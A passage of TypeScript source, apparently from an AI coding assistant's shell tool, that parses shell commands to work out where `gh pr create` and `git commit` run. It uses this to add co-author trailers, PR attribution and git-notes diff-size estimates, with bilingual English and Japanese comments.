        }
        case 'command': {
          const programName = commandNodeProgramName(node);
          // An undecodable program name (an expansion or an escape we cannot
          // evaluate) could be any builtin, including a directory changer.
          // Falling through would silently attribute the create to the current
          // directory; fail closed instead.
          // デコードできないプログラム名（評価できない展開やエスケープ）は、ディレクトリ変更を含む
          // どのビルトインでもありうる。素通しすると create を現在のディレクトリに黙って帰属させてしまうので、
          // 代わりに安全側に倒す。
          if (programName === undefined) {
            opaque = true;
            return dir;
          }
          const program = programBasename(programName);
          // A same-named function shadows the builtin, so `cd()` / `pushd()` /
          // `gh()` moving or creating nothing here is mis-attributed if we
          // trust the name alone. No later command of that name is provable.
          // 同名の関数はビルトインを上書きするので、ここで何も移動・作成しない `cd()` / `pushd()` / `gh()` を
          // 名前だけで信用すると帰属を誤る。以後その名前のコマンドはどれも証明できない。
          if (shadowed.has(program)) {
            opaque = true;
            return dir;
          }
          const candidateText = createCandidateText(node);
          const candidateRunsCreate = commandRunsGhPrCreate(candidateText);
          // These prefixes hide the command whose cwd semantics matter:
          // `command cd`, `builtin cd`, `time cd`, or `command env -C … gh`.
          // An unrelated `command printf` must not block a later provable cd.
          // これらの接頭辞は cwd の意味が重要なコマンドを隠す: `command cd`、`builtin cd`、`time cd`、
          // `command env -C … gh`。無関係な `command printf` で後続の証明可能な cd を妨げてはならない。
          if (
            ['command', 'builtin', 'time'].includes(program) &&
            (candidateRunsCreate ||
              node.namedChildren.some((c) =>
                DIRECTORY_CHANGING_COMMANDS.has(programBasename(c.text)),
              ))
          ) {
            opaque = true;
            return dir;
          }
          // A trap can run an arbitrary cd between any later two commands.
          // trap は後続の任意の 2 コマンドの間で任意の cd を実行しうる。
          if (program === 'trap') {
            opaque = true;
            return dir;
          }
          // A quoted `bash -c`/`sh -c` body is a separate shell program. Only
          // a body that the execution gate recognises as a create is opaque;
          // `sh -c 'echo ok' && cd w && gh pr create` remains resolvable.
          // クォートされた `bash -c`/`sh -c` の本体は別のシェルプログラムである。実行ゲートが create と
          // 認識する本体だけを opaque にするので、`sh -c 'echo ok' && cd w && gh pr create` は解決可能なまま。
          if (
            ['bash', 'sh', 'zsh', 'dash', 'ksh'].includes(program) &&
            node.namedChildren.some(
              (c) => c.type === 'word' && c.text === '-c',
            ) &&
            commandRunsGhPrCreate(node.text)
          ) {
            opaque = true;
            return dir;
          }
          if (commandCreatesWorktree(node)) {
            // The snapshot precedes spawn, so a worktree created by this very
            // command does not exist yet. findGitRoot on its future path would
            // find the launch repo and snapshot the wrong branch. Fail closed
            // for any worktree creation before the create.
            // スナップショットは起動前に取るので、このコマンド自身が作る worktree はまだ存在しない。
            // その将来のパスに対する findGitRoot は起動元のリポジトリを見つけ、誤ったブランチを
            // スナップショットしてしまう。create より前の worktree 作成はすべて安全側に倒す。
            opaque = true;
            return dir;
          }
          // A GUARANTEED `shopt -s lastpipe` proves lastpipe on. Behind `&&` /
          // `||` / `&` it may or may not run (`true && …` enables it, `false &&
          // …` does not), so the state is UNCERTAIN — not proven off. Modeling
          // it as off would discard the final element's possible parent effects
          // and silently query a directory the create never ran in. A `shopt -u
          // lastpipe` invalidates any proven-on state: guaranteed it proves
          // lastpipe off; conditional it may disable, so the state becomes
          // uncertain ONLY if it could have been on — a possible disable cannot
          // enable an option already proven off. Leaving a proven-on flag set
          // would grant a later final element current-shell semantics it no
          // longer has.
          //
          // 日本語
          // 「確実に実行される」`shopt -s lastpipe` は lastpipe 有効を証明する。`&&` / `||` / `&` の後ろでは
          // 実行されるかどうか分からない（`true && …` なら有効化、`false && …` ならされない）ので、状態は
          // 「無効と証明」ではなく「不確定」になる。無効とモデル化すると、最後の要素の親への影響の可能性を
          // 捨て、create が実行されていないディレクトリに黙って問い合わせてしまう。`shopt -u lastpipe` は
          // 有効と証明済みの状態を無効にする。確実に実行されるなら lastpipe 無効を証明し、条件付きなら
          // 無効化される「かもしれない」ので、有効だった可能性がある場合に「だけ」状態を不確定にする
          // （無効化の可能性は、無効と証明済みのオプションを有効にはできない）。有効フラグを立てたままにすると、
          // 後続の最後の要素に、もはや持たない現在シェルでの実行という意味を与えてしまう。
          if (
            program === 'shopt' &&
            node.namedChildren.some(
              (c) => c.type === 'word' && c.text === 'lastpipe',
            )
          ) {
            const enables = node.namedChildren.some(
              (c) => c.type === 'word' && c.text === '-s',
            );
            const disables = node.namedChildren.some(
              (c) => c.type === 'word' && c.text === '-u',
            );
            if (enables) {
              if (guaranteed) {
                lastpipeEnabled = true;
              } else {
                lastpipeUncertain = true;
              }
            } else if (disables) {
              if (guaranteed) {
                lastpipeEnabled = false;
                lastpipeUncertain = false;
              } else {
                lastpipeUncertain = lastpipeEnabled || lastpipeUncertain;
                lastpipeEnabled = false;
              }
            }
          }
          if (candidateRunsCreate) {
            const shiftSet =
              program === 'env'
                ? ENV_FLAGS_SHIFT_CWD
                : program === 'sudo'
                  ? SUDO_FLAGS_SHIFT_CWD
                  : undefined;
            if (
              shiftSet &&
              node.namedChildren.some((c) => isShiftCwdFlag(c.text, shiftSet))
            ) {
              opaque = true;
            } else {
              const args = node.namedChildren;
              let repoFlagSeen = false;
              for (let i = 0; i < args.length; i++) {
                const arg = args[i]!;
                const text = arg.text;
                if (
                  arg.type === 'word' &&
                  (text === '--repo' || text === '-R')
                ) {
                  repoFlagSeen = true;
                  createRepo = literalShellValue(args[i + 1]);
                } else if (
                  text.startsWith('--repo=') ||
                  text.startsWith('-R=')
                ) {
                  // `--repo=o/r` is one word; `--repo='o/r'` is a concatenation
                  // of the `--repo=` word and a quoted value. Decode the whole
                  // node, then drop the prefix, so quotes are not kept.
                  // `--repo=o/r` は 1 単語だが、`--repo='o/r'` は `--repo=` という単語とクォートされた値の
                  // 連結（concatenation）である。ノード全体をデコードしてから接頭辞を落とすので、クォートは残らない。
                  repoFlagSeen = true;
                  const prefix = text.startsWith('--repo=') ? '--repo=' : '-R=';
                  const decoded = literalShellValue(arg);
                  createRepo =
                    decoded === undefined
                      ? undefined
                      : decoded.slice(prefix.length);
                } else if (
                  arg.type === 'word' &&
                  text.startsWith('-R') &&
                  text.length > 2
                ) {
                  // Attached short form `-Ro/r`.
                  // 値を連結した短縮形 `-Ro/r`。
                  repoFlagSeen = true;
                  createRepo = text.slice(2);
                } else {
                  continue;
                }
                break;
              }
              found = dir;
              // An explicit repo flag whose value cannot be decoded is
              // unprovable, not absent: fail closed instead of silently
              // attributing to the derived directory.
              // 値をデコードできない明示的なリポジトリ指定フラグは「無い」のではなく「証明不能」である。
              // 導出したディレクトリに黙って帰属させず、安全側に倒す。
              if (repoFlagSeen && createRepo === undefined) opaque = true;
            }
            return dir;
          }
          // A path-qualified program named cd/pushd/popd/eval/source/. is an
          // external executable running in a child; it cannot move this shell,
          // so the directory is unprovable rather than the builtin's target.
          // パス付きで cd/pushd/popd/eval/source/. という名前のプログラムは子プロセスで動く外部実行ファイルで、
          // このシェルを移動させられない。よってディレクトリはビルトインの行き先ではなく「証明不能」とする。
          if (
            DIRECTORY_CHANGING_COMMANDS.has(program) &&
            /[/\\]/.test(programName)
          ) {
            opaque = true;
            return dir;
          }
          // `eval`/`source`/`.` run code in this shell that can move it
          // without naming a target here, and `popd` rotates a stack we do
          // not model. None of them is attributable from the command text.
          // `eval`/`source`/`.` はここで行き先を書かずにこのシェルを移動させうるコードを実行し、`popd` は
          // モデル化していないスタックを回転させる。いずれもコマンド文字列からは帰属先を決められない。
          if (
            program === 'popd' ||
            program === 'eval' ||
            program === 'source' ||
            program === '.'
          ) {
            opaque = true;
            return dir;
          }
          if (program === 'cd' || program === 'pushd') {
            // `pushd -n DIR` pushes DIR without entering it, and `pushd -N` /
            // `+N` rotate the stack. Any option therefore means this is not a
            // plain directory change, however literal the target looks.
            // `pushd -n DIR` は DIR に入らずにスタックへ積むだけで、`pushd -N` / `+N` はスタックを回転させる。
            // よって何らかのオプションがあれば、行き先がどれほどリテラルに見えても単純なディレクトリ変更ではない。
            if (
              program === 'pushd' &&
              node.namedChildren.some(
                (c) =>
                  c.type === 'word' && c.text.startsWith('-') && c.text !== '-',
              )
            ) {
              opaque = true;
              return dir;
            }
            const target = literalCdTarget(node);
            // `pushd +N` / `pushd -N` rotate the directory stack instead of
            // naming a path; only `cd` may treat `+1` as a directory name.
            // A command that sets CDPATH reroutes relative targets through
            // its entries, so only an absolute target stays provable.
            // `pushd +N` / `pushd -N` はパスを指定するのではなくディレクトリスタックを回転させる。`+1` を
            // ディレクトリ名として扱ってよいのは `cd` だけ。CDPATH を設定するコマンドは相対パスの行き先を
            // その各エントリ経由で変えるので、証明可能なのは絶対パスの行き先だけになる。
            if (
              target === undefined ||
              (program === 'pushd' && /^[+-]\d+$/.test(target)) ||
              (cdpathSet && !path.isAbsolute(target))
            ) {
              opaque = true;
              return dir;
            }
            return path.resolve(dir, target);
          }
          return dir;
        }
        default: {
          // A subshell / command substitution / process substitution runs in a
          // child: its cd cannot leak to this shell, so a create OUTSIDE it is
          // provably at the incoming directory and needs no notice. A worktree
          // created inside it still lands on disk before spawn, though, so a
          // later cd into it would snapshot the wrong branch — stay fail-closed.
          // A create INSIDE a moving subshell runs in a directory this walk does
          // not attribute; like the brace/if body siblings, surface that as a
          // visible fallback rather than a silent miss. Scope it to a create
          // inside so `(cd WT); gh pr create` (create outside) is not flagged.
          //
          // 日本語
          // サブシェル / コマンド置換 / プロセス置換は子プロセスで実行される。その中の cd はこのシェルに
          // 漏れないので、その「外」の create は入ってきたディレクトリで実行されることが証明でき、通知は不要。
          // ただしその中で作成された worktree は起動前にディスク上に存在することになるので、その後の cd で
          // そこへ移ると誤ったブランチをスナップショットする — 安全側に倒したままにする。
          // 移動する子シェルの「中」の create は、この走査が帰属先を決めないディレクトリで実行される。
          // 波括弧/if 本体の兄弟ケースと同様、黙って取りこぼすのではなく目に見えるフォールバックとして通知する。
          // 対象は中に create がある場合に限定し、`(cd WT); gh pr create`（create は外）は検出しない。
          if (
            node.type === 'subshell' ||
            node.type === 'command_substitution' ||
            node.type === 'process_substitution'
          ) {
            if (subtreeCreatesWorktree(node)) opaque = true;
            else if (
              subtreeRunsGhPrCreate(node) &&
              subtreeMayChangeDirectory(node)
            ) {
              opaque = true;
            }
            return dir;
          }
          // Compound statements and control flow run in THIS shell: a directory
          // change inside them is not attributable from here, but a subtree
          // that never moves the directory cannot cost us a binding either.
          // A function definition inside can still shadow a later builtin even
          // when its body contains no cd; register it conservatively. A readonly
          // declaration in current-shell control flow (`if true; then readonly
          // -f cd; fi`) also blocks a later unset, so record it — but not when it
          // sits inside a nested child context, whose effects die with it.
          // A function body executes only when the function is transitively
          // invoked from an executable call site, so its readonly marks count
          // only for such functions; a call inside a dormant body does not
          // activate another function's effects.
          //
          // 日本語
          // 複合文と制御構文は「このシェル」で実行される。その中のディレクトリ変更はここからは帰属先を
          // 決められないが、ディレクトリを一切移動しないサブツリーなら紐付けを失うこともない。
          // 中の関数定義は、本体に cd が無くても後続のビルトインを上書きしうるので、保守的に登録する。
          // 現在シェルの制御構文内の readonly 宣言（`if true; then readonly -f cd; fi`）も後続の unset を
          // 妨げるので記録する — ただし、効果が子とともに消える入れ子の子コンテキスト内にある場合は除く。
          // 関数本体が実行されるのは、実行される呼び出し箇所から推移的に呼ばれる場合だけなので、
          // readonly 指定が有効なのはそのような関数だけ。休眠中の本体内の呼び出しは他の関数の効果を有効化しない。
          const invoked = invokedFunctionNames(node);
          const stack: Array<{ n: ShellSyntaxNode; child: boolean }> = [
            { n: node, child: false },
          ];
          while (stack.length > 0) {
            const { n: current, child } = stack.pop()!;
            if (current.type === 'function_definition') {
              const name = current.childForFieldName('name')?.text;
              if (name) shadowed.add(name);
              // An uncalled body is dormant: its readonly declarations have not
              // executed and must not block a later unset. A called body runs in
              // this shell, so descend to record its readonly marks.
              // 呼ばれない本体は休眠状態で、その readonly 宣言は実行されておらず後続の unset を妨げては
              // ならない。呼ばれる本体はこのシェルで実行されるので、降りていって readonly 指定を記録する。
              if (name && !invoked.has(name)) continue;
            }
            const nowChild =
              child ||
              current.type === 'subshell' ||
              current.type === 'command_substitution' ||
              current.type === 'process_substitution';
            if (!nowChild) {
              const readonlyDecl = readonlyFunctionDeclaration(current);
              if (readonlyDecl) {
                if (readonlyDecl.targets === undefined) {
                  readonlyUncertain = true;
                } else {
                  for (const t of readonlyDecl.targets)
                    readonlyFunctions.add(t);
                }
              }
            }
            if (current.type === 'pipeline') {
              // With lastpipe proven on OR uncertain in current-shell context
              // the FINAL element may run in THIS shell, so its readonly mark
              // survives; every preceding element is still a child. Mirror the
              // top-level pipeline arm.
              // 現在シェルのコンテキストで lastpipe が有効と証明済み、または不確定なら、「最後の」要素は
              // このシェルで実行されうるので、その readonly 指定は残る。それより前の要素は依然として子。
              // トップレベルの pipeline 分岐と同じ扱いにする。
              const elements = current.namedChildren;
              for (let i = 0; i < elements.length; i++) {
                const isLast = i === elements.length - 1;
                stack.push({
                  n: elements[i]!,
                  child:
                    nowChild ||
                    !(isLast && (lastpipeEnabled || lastpipeUncertain)),
                });
              }
              continue;
            }
            for (const c of current.namedChildren) {
              stack.push({ n: c, child: nowChild });
            }
          }
          if (subtreeMayChangeDirectoryInThisShell(node)) opaque = true;
          // A create inside a moving child nested in this body still runs in a
          // directory the walk does not attribute; keep the fallback signal the
          // child-only-cd exemption above must not remove.
          // この本体に入れ子になった「移動する子」の中の create は、走査が帰属先を決めないディレクトリで
          // 実行される。上の「子だけの cd は対象外」という免除で消してはならないフォールバック通知を維持する。
          if (subtreeHasCreateInMovingChild(node)) opaque = true;
          return dir;
        }
      }
    };

    visit(root, launchDir);

    if (opaque) return { kind: 'opaque' };
    // Compare resolved forms: `cd /test/dir` from a launch dir of `/test/dir`
    // is a no-op, but path.resolve spells it with the platform's separators
    // (and a drive on Windows), so a raw string comparison would report a
    // resolved directory that is really the launch one.
    // 解決済みの形で比較する。起動ディレクトリ `/test/dir` からの `cd /test/dir` は no-op だが、
    // path.resolve はプラットフォームの区切り文字（Windows ではドライブ名も）で表すので、生の文字列比較だと
    // 実際は起動ディレクトリなのに「解決済みディレクトリ」と報告してしまう。
    if (
      found === undefined ||
      path.resolve(found) === path.resolve(launchDir)
    ) {
      return { kind: 'launch' };
    }
    return { kind: 'resolved', directory: found, repository: createRepo };
  } finally {
    // The tree lives in WASM memory; every other parseShellCommand consumer
    // releases it, and a daemon session outlives many creates.
    // 構文木は WASM メモリ上にある。他の parseShellCommand 利用箇所もすべて解放しており、デーモンセッションは
    // 多数の create より長生きする（解放しないとメモリリークになる）。
    // 【補足】try/finally で、早期 return や例外があっても必ず解放する（Java の try-finally と同じ）。
    tree.delete();
  }
}

/**
 * Detect whether the attributable `git commit` invocation in
 * `command` carries the `--amend` flag. Used so attachCommitAttribution
 * can switch the diff range from `${postHead}~1..${postHead}` (the
 * amended commit vs its parent — too broad for amend, since the
 * amended commit's parent is the original commit's parent, so this
 * diff lumps both commits' worth of changes) to
 * `${preHead}..${postHead}` (the actual amend delta — `preHead` was
 * captured synchronously before spawn and is the pre-amend SHA).
 *
 * Only the *first* commit segment that runs in the same cwd as the
 * shell tool counts. `git -C ../other commit --amend && git commit -m x`
 * must not flip the diff range for the second (fresh) commit, since
 * `preHead` would be the inner repo's SHA there, not ours.
 *
 * Recognition matches the other commit walks: leading shell
 * control-flow/noise keywords are skipped and the program is matched on
 * its basename, so a loose spelling still gets the amend-range diff.
 *
 * 日本語
 * `command` 内の帰属付与対象の `git commit` 呼び出しが `--amend` フラグを持つかを検出する。
 * attachCommitAttribution が差分範囲を `${postHead}~1..${postHead}`（amend 後のコミットとその親。
 * amend 後のコミットの親は元コミットの親なので、両コミット分の変更がまとめて入ってしまい amend には広すぎる）
 * から `${preHead}..${postHead}`（実際の amend 差分。`preHead` は起動前に同期的に取得した amend 前の SHA）
 * に切り替えるために使う。
 *
 * 数えるのは、シェルツールと同じ cwd で実行される「最初の」コミットセグメントだけ。
 * `git -C ../other commit --amend && git commit -m x` で 2 つ目（新規）のコミットの差分範囲を切り替えては
 * ならない。そこでの `preHead` は我々ではなく内側のリポジトリの SHA になるため。
 *
 * 認識方法は他のコミット走査と同じ。先頭のシェル制御構文/ノイズキーワードを読み飛ばし、プログラムを
 * basename で照合するので、緩い書き方でも amend 範囲の差分が得られる。
 */
function isAmendCommit(command: string, cwd: string): boolean {
  let cwdShifted = false;
  for (const sub of splitCommands(command)) {
    const rawTokens = tokeniseSegment(sub);
    if (!rawTokens || rawTokens.length === 0) continue;
    const tokens = skipCommitRecognitionNoise(rawTokens);
    if (!tokens) continue;
    const program = programBasename(tokens[0]!);
    if (program === 'cd' || program === 'pushd') {
      if (!cwdShifted && cdTargetMayChangeRepo(tokens, cwd)) cwdShifted = true;
      continue;
    }
    if (program === 'popd') {
      cwdShifted = true;
      continue;
    }
    if (program !== 'git') continue;
    const { subcommand, changesCwd } = parseGitInvocation(tokens);
    if (subcommand === 'commit' && !cwdShifted && !changesCwd) {
      return (
        tokens.includes('--amend') ||
        tokens.some((t) => t.startsWith('--amend='))
      );
    }
    if (changesCwd && !cwdShifted) cwdShifted = true;
  }
  return false;
}

/**
 * Locate the character range of the *first* attributable
 * `git commit` invocation in the (potentially compound) command, or
 * `null` if none is attributable in the current cwd. The range
 * covers the segment as `splitCommands` tokenised it — i.e. just
 * the `git commit ...` part, NOT later `&& git tag -m ...` or
 * earlier `git status &&` segments.
 *
 * Recognition is the loose one shared with `gitCommitContext`
 * (`skipCommitRecognitionNoise`, #12514): leading
 * control-flow/noise keywords are skipped and the program is matched
 * on its basename, so the spellings that walk accepts (`then git
 * commit`, `time git commit`, `! git commit`, `/usr/bin/git commit`)
 * earn their `Co-authored-by` trailer here too. The returned range
 * covers the whole segment including any skipped keyword; the caller's
 * `-m` rewrite is scoped by regex and unaffected by the prefix.
 *
 * That is recognition alignment, NOT a universal "amend-exempt implies
 * trailer" invariant, and no edit to this function can make it one:
 * this walk reads the RAW command while registration reads
 * `stripShellWrapper(this.params.command)`, so a commit hidden inside a
 * `bash -c '…'` wrapper registers (and earns the exemption) while the
 * rewriter is deliberately a no-op — see the wrapper note in
 * `addCoAuthorToGitCommit`.
 *
 * Skipping the noise keywords also NARROWS one case, deliberately: a
 * `cd` spelled behind a keyword (`if …; then cd "$CI_DIR"; fi && git
 * commit`) now reaches the `cdTargetMayChangeRepo` latch and suppresses
 * recognition — the trailer here and, through the same shared helper,
 * `gitCommitContext`'s `attributableInCwd` (registration + git-notes) —
 * where the pre-#12514 `tokens[0]`-only walk saw `then` and ignored the
 * `cd` entirely. That includes a branch that never executes.
 * `splitCommands` evaluates nothing, so a false
 * branch and a true branch produce identical segment sequences: any
 * loosening that recovers the never-executed `cd` also recovers
 * stamping our trailer onto a commit in a DIFFERENT repository
 * (`if true; then cd <other>; fi && git commit`). Missing a trailer is
 * the conservative half of that trade-off, matching `cwdShifted`'s
 * stated intent ("better miss than corrupt unrelated repos"). Pinned by
 * the `if false; then cd …` row in
 * `shell.session-commit-tracking.test.ts`.
 *
 * Used by `addCoAuthorToGitCommit` to scope the `-m` regex rewrite
 * so a later `git tag -m "..."` (different sub-command in the same
 * compound) can't be mistaken for the commit message.
 *
 * 日本語
 * （複合の可能性がある）コマンド内で、帰属付与可能な「最初の」`git commit` 呼び出しの文字範囲を求める。
 * 現在の cwd で帰属付与可能なものが無ければ `null`。範囲は `splitCommands` がトークン化したセグメント、
 * つまり `git commit ...` 部分だけを覆い、後続の `&& git tag -m ...` や前の `git status &&` は含まない。
 *
 * 認識は `gitCommitContext` と共有する緩い方式（`skipCommitRecognitionNoise`、#12514）。先頭の
 * 制御構文/ノイズキーワードを読み飛ばし、プログラムを basename で照合するので、その走査が受け付ける書き方
 * （`then git commit`、`time git commit`、`! git commit`、`/usr/bin/git commit`）はここでも
 * `Co-authored-by` トレーラーを得る。返す範囲は読み飛ばしたキーワードも含むセグメント全体だが、
 * 呼び出し側の `-m` 書き換えは正規表現で範囲を絞るので接頭辞の影響を受けない。
 *
 * これは認識方法の揃え込みであって、「amend 免除なら必ずトレーラーが付く」という普遍的な不変条件ではなく、
 * この関数をどう編集してもそうはならない。この走査は「生の」コマンドを読み、登録側は
 * `stripShellWrapper(this.params.command)` を読むので、`bash -c '…'` ラッパー内に隠れたコミットは登録され
 * （免除も得る）一方、書き換え処理は意図的に何もしない — `addCoAuthorToGitCommit` のラッパーに関する注記を参照。
 *
 * ノイズキーワードを読み飛ばすことで、意図的に「狭まる」ケースも 1 つある。キーワードの後ろに書かれた
 * `cd`（`if …; then cd "$CI_DIR"; fi && git commit`）は `cdTargetMayChangeRepo` のラッチに到達して認識を
 * 抑止するようになった — ここでのトレーラーと、同じ共有ヘルパーを通じて `gitCommitContext` の
 * `attributableInCwd`（登録 + git notes）の両方が抑止される。#12514 以前の `tokens[0]` だけの走査は
 * `then` を見て `cd` を完全に無視していた。これには実行されない分岐も含まれる。`splitCommands` は何も
 * 評価しないので、偽の分岐と真の分岐は同一のセグメント列を生む。実行されない `cd` を取り戻すような
 * 緩和はすべて、「別の」リポジトリのコミットにトレーラーを付ける事態（`if true; then cd <other>; fi && git commit`）
 * も取り戻してしまう。トレーラーを取りこぼす方がそのトレードオフの保守的な側であり、`cwdShifted` の
 * 意図（「無関係なリポジトリを壊すより取りこぼす方がよい」）に合う。`shell.session-commit-tracking.test.ts`
 * の `if false; then cd …` の行で固定されている。
 *
 * `addCoAuthorToGitCommit` が `-m` の正規表現書き換えの範囲を絞るのに使う。これにより、同じ複合コマンド内の
 * 後続の `git tag -m "..."`（別サブコマンド）をコミットメッセージと取り違えない。
 */
function findAttributableCommitSegment(
  command: string,
  cwd: string,
): { start: number; end: number } | null {
  let cursor = 0;
  let cwdShifted = false;
  for (const sub of splitCommands(command)) {
    const start = command.indexOf(sub, cursor);
    if (start < 0) {
      // splitCommands strips line continuations (`\<newline>`) and
      // some whitespace, so the trimmed segment text may not appear
      // verbatim in the original command. Log so a multi-line
      // command silently dropping its trailer is at least visible
      // when QWEN_DEBUG_LOG_FILE is set.
      //
      // 日本語
      // splitCommands は行継続（`\<改行>`）や一部の空白を取り除くので、整形後のセグメント文字列が元の
      // コマンド中にそのまま現れないことがある。複数行コマンドでトレーラーが黙って落ちても、
      // QWEN_DEBUG_LOG_FILE 設定時には少なくとも見えるようにログを出す。
      debugLogger.warn(
        `findAttributableCommitSegment: cannot map segment "${sub.slice(0, 60)}" ` +
          `back to the original command (likely line-continuation / whitespace mismatch).`,
      );
      continue;
    }
    const end = start + sub.length;
    cursor = end;
    const tokens = tokeniseSegment(sub);
    if (!tokens || tokens.length === 0) continue;
    const looseTokens = skipCommitRecognitionNoise(tokens);
    if (!looseTokens) continue;
    const program = programBasename(looseTokens[0]!);
    if (program === 'cd' || program === 'pushd') {
      // Mirror gitCommitContext's cd/pushd heuristic: targets that keep
      // us inside this repository are treated as in-repo, so
      // `cd subdir && git commit ...` and `cd /abs/repo && git commit ...`
      // still find the segment.
      // gitCommitContext の cd/pushd ヒューリスティックと同じ扱い。このリポジトリ内に留まる行き先は
      // リポジトリ内とみなすので、`cd subdir && git commit ...` や `cd /abs/repo && git commit ...` でも
      // セグメントを見つけられる。
      if (!cwdShifted && cdTargetMayChangeRepo(looseTokens, cwd)) {
        cwdShifted = true;
      }
      continue;
    }
    if (program === 'popd') {
      cwdShifted = true;
      continue;
    }
    if (program === 'git') {
      const { subcommand, changesCwd } = parseGitInvocation(looseTokens);
      if (subcommand === 'commit' && !cwdShifted && !changesCwd) {
        return { start, end };
      }
      // Mirror `gitCommitContext`'s latch, which only trips on a
      // NON-commit `git -C …`: a redirected `git -C ../other commit` is
      // a commit this walk has already decided about (not attributable
      // in our cwd, so not returned above), and latching on it would
      // cost a *later* in-cwd commit its trailer — the exact chain
      // `gitCommitContext` still calls attributable, so the two sides
      // would disagree. `git -C ../other status` keeps latching: that
      // is the cwd-elsewhere intent signal the latch exists for.
      //
      // 日本語
      // `gitCommitContext` のラッチと揃える。あちらは「コミット以外の」`git -C …` でだけ立つ。向け先を変えた
      // `git -C ../other commit` はこの走査がすでに判断済みのコミット（cwd では帰属付与不可なので上では
      // 返していない）であり、それでラッチを立てると「後続の」cwd 内コミットがトレーラーを失う —
      // それは `gitCommitContext` が依然として帰属付与可能とみなすチェーンなので、両者の判断が食い違ってしまう。
      // `git -C ../other status` では引き続きラッチを立てる。それこそがラッチの目的である「cwd 以外で作業する」
      // 意図のシグナルだから。
      if (subcommand !== 'commit' && changesCwd && !cwdShifted) {
        cwdShifted = true;
      }
    }
  }
  return null;
}

/**
 * Locate the character range of the `gh pr create` (or alias
 * `gh pr new`) segment in a potentially compound command. Used by
 * `addAttributionToPR` so the `--body`/`-b` rewrite is scoped to
 * just that segment — without scoping, a command like
 * `curl -b "session=abc" && gh pr create --body "summary"` would
 * have the regex match `curl`'s `-b` cookie flag and inject
 * attribution there.
 *
 * 日本語
 * 複合の可能性があるコマンド内で、`gh pr create`（またはエイリアスの `gh pr new`）セグメントの文字範囲を
 * 求める。`addAttributionToPR` が `--body`/`-b` の書き換え範囲をそのセグメントだけに絞るために使う。
 * 範囲を絞らないと、`curl -b "session=abc" && gh pr create --body "summary"` のようなコマンドで
 * 正規表現が `curl` の `-b`（Cookie 指定フラグ）にマッチし、そこに帰属情報を注入してしまう。
 */
function findGhPrCreateSegment(
  command: string,
): { start: number; end: number } | null {
  let cursor = 0;
  for (const sub of splitCommands(command)) {
    const start = command.indexOf(sub, cursor);
    if (start < 0) {
      debugLogger.warn(
        `findGhPrCreateSegment: cannot map segment "${sub.slice(0, 60)}" ` +
          `back to the original command (likely line-continuation / whitespace mismatch).`,
      );
      continue;
    }
    const end = start + sub.length;
    cursor = end;
    const tokens = tokeniseSegment(sub);
    if (!tokens || tokens[0] !== 'gh') continue;
    const rest = parseGhInvocation(tokens);
    if (rest[0] === 'pr' && (rest[1] === 'create' || rest[1] === 'new')) {
      return { start, end };
    }
  }
  return null;
}

/**
 * Approximate characters per text line for the diff-size proxy.
 * `numstat` reports added+deleted line counts; we multiply by this
 * constant to get a coarse "change magnitude" the per-file AI
 * accumulator can be clamped against. The downstream `aiChars` /
 * `humanChars` fields in the git-notes payload are literally
 * (lines × this constant) — they are NOT real character counts.
 * See the `FileAttributionDetail` interface doc for the consequences
 * for consumers that aggregate the raw values.
 *
 * 日本語
 * 差分サイズの代理指標に使う、1 テキスト行あたりのおおよその文字数。`numstat` は追加+削除の行数を
 * 報告するので、この定数を掛けて、ファイルごとの AI 寄与量の累積値を上限で抑える（clamp）ための大まかな
 * 「変更量」を得る。git notes ペイロード下流の `aiChars` / `humanChars` フィールドは文字どおり
 * （行数 × この定数）であり、実際の文字数ではない。生の値を集計する利用側への影響は
 * `FileAttributionDetail` インターフェースのドキュメントを参照。
 */
const APPROX_CHARS_PER_LINE = 40;
/**
 * Fallback diff-size proxy for binary files. `numstat` reports `-`
 * (instead of integer counts) for any non-text blob, so we can't
 * compute a per-line estimate; this flat value lets the entry
 * survive into the payload at a consistent (if coarse) size.
 * Same heuristic-not-literal caveat as `APPROX_CHARS_PER_LINE` —
 * a 5 MB image change and a 1-byte binary tweak both report this
 * value.
 *
 * 日本語
 * バイナリファイル用の差分サイズ代理指標のフォールバック値。`numstat` はテキストでない blob に対して
 * （整数の行数の代わりに）`-` を報告するので行単位の見積もりができない。この固定値により、そのエントリも
 * 一貫した（大まかな）サイズでペイロードに残る。`APPROX_CHARS_PER_LINE` と同じく「文字どおりの値ではなく
 * ヒューリスティック」という注意が当てはまり、5 MB の画像変更も 1 バイトのバイナリ変更も同じ値を報告する。
 */
const BINARY_DIFF_SIZE_FALLBACK = 1024;

/**
 * Parse `git diff --numstat` output into a `path → approximate change
 * size` map for attribution accounting. The result feeds in as the
 * denominator clamp for `aiChars`, so missing entries would silently
 * drop a file from attribution — every changed file must land in the
 * map.
 *
 * `--numstat` is preferred over `--stat` because the columns are exact
 * integers (no graphical bars to parse). Each line is:
 *   `<additions>\t<deletions>\t<path>`
 * For binary files, both counts are `-`; we fall back to a fixed
 * estimate so binary-only changes still get a non-zero entry.
 *
 * The `(adds + dels) * 40` figure remains a heuristic — git diff has no
 * cheap way to surface exact character counts. The clamp in
 * `generateNotePayload` keeps the math consistent (aiChars never
 * exceeds diffSize), so the heuristic drives the precision of the
 * percentage but cannot make `aiChars + humanChars` diverge from
 * `diffSize`.
 *
 * Rename notations (`{old => new}` and bare `old => new`) are
 * normalized to the new path so lookups match `--name-only` output.
 *
 * Exported for unit testing — the function is otherwise an
 * implementation detail of `attachCommitAttribution`.
 *
 * 日本語
 * `git diff --numstat` の出力を、帰属情報の集計用に `パス → おおよその変更量` のマップへ変換する。
 * 結果は `aiChars` の分母側の上限として使われるので、エントリが欠けるとそのファイルが帰属情報から
 * 黙って落ちる — 変更されたすべてのファイルがマップに入らなければならない。
 *
 * `--stat` より `--numstat` を使うのは、列が正確な整数だから（パースすべきグラフのバーが無い）。各行は
 *   `<追加行数>\t<削除行数>\t<パス>`
 * バイナリファイルではどちらの数も `-` になるので、固定の見積もり値にフォールバックし、バイナリだけの
 * 変更でもゼロでないエントリを得られるようにする。
 *
 * `(追加 + 削除) * 40` という値はあくまでヒューリスティック — git diff には正確な文字数を安価に得る方法が無い。
 * `generateNotePayload` の上限処理で計算の整合性（aiChars が diffSize を超えない）が保たれるので、
 * ヒューリスティックはパーセンテージの精度には影響するが、`aiChars + humanChars` を `diffSize` から
 * ずらすことはない。
 *
 * リネーム表記（`{old => new}` と素の `old => new`）は新しいパスに正規化し、`--name-only` の出力と
 * 照合できるようにする。
 *
 * 単体テストのために export している — それ以外では `attachCommitAttribution` の実装詳細である。
 */
export function parseNumstat(numstatOutput: string): Map<string, number> {
  const sizes = new Map<string, number>();
